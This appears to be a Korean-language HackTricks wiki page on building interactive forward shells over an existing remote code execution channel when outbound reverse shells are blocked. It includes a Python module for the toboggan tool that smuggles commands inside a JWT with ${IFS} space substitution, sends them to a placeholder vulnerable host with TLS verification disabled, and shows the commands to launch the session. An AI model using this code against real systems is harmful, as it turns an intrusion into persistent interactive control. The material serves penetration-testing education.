# <span class="translation-source-anchor" id="forward-shells-over-an-existing-rce-channel"></span>기존 RCE 채널을 통한 포워드 셸

{{#include ../banners/hacktricks-training.md}}


RCE를 사용할 수 있지만 방화벽, NAT 또는 아웃바운드 필터링으로 리버스 셸이 차단되는 경우, RCE 채널을 통한 포워드 셸로 반대화형 세션을 만들 수 있습니다.<sup>[[1]](#references)</sup>

이 용도에 권장되는 도구는 [toboggan](https://github.com/n3rada/toboggan.git)으로, 명령 실행 프리미티브를 대화형 세션으로 감싸 줍니다.<sup>[[1]](#references)</sup>

대상 시스템의 RCE 환경에 맞게 Python 모듈을 만들어 toboggan을 사용하세요. 이 모듈의 인터페이스는 명령 출력을 반환하는 `execute(command, timeout)` 함수를 필요로 합니다.<sup>[[1]](#references)</sup> 예를 들어 `nix.py`라는 모듈은 다음과 같이 구성할 수 있습니다:

```python3
import jwt
import httpx

def execute(command: str, timeout: float = None) -> str:
    # Generate JWT Token embedding the command, using space-to-${IFS} substitution for command execution
    token = jwt.encode(
        {"cmd": command.replace(" ", "${IFS}")}, "!rLsQaHs#*&L7%F24zEUnWZ8AeMu7^", algorithm="HS256"
    )

    response = httpx.get(
        url="https://vulnerable.io:3200",
        headers={"Authorization": f"Bearer {token}"},
        timeout=timeout,
        # ||BURP||
        verify=False,
    )

    # Check if the request was successful
    response.raise_for_status()

    return response.text
```

현재 toboggan 명령줄 형식으로 모듈을 실행합니다:<sup>[[1]](#references)</sup>

```shell
toboggan nix.py
```

이렇게 하면 대화형 세션이 시작됩니다. 내장 Burp Suite 백엔드를 사용하려면 `toboggan --request burp_request.xml`을 사용하고, 명령 래퍼 백엔드를 사용하려면 `toboggan --exec-wrapper '<command_template>'`을 사용하세요.<sup>[[1]](#references)</sup>

다른 방법으로는 `IppSec`의 포워드 셸 구현 [**https://github.com/IppSec/forward-shell**](https://github.com/IppSec/forward-shell)을 사용할 수 있습니다.<sup>[[2]](#references)</sup>

다음 부분을 수정해야 합니다:<sup>[[2]](#references)</sup>

- 취약한 호스트의 URL
- 페이로드의 접두사와 접미사(있는 경우)
- 페이로드를 전송하는 방식(헤더? 데이터? 추가 정보?)

그런 다음 **명령을 전송**하거나 **`upgrade` 명령**을 사용해 완전한 PTY를 얻을 수 있습니다. 구현은 약 1.3초 간격으로 출력을 폴링합니다.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [터보건](https://github.com/n3rada/toboggan)
- [2] [포워드 셸](https://github.com/IppSec/forward-shell)

{{#include ../banners/hacktricks-training.md}}
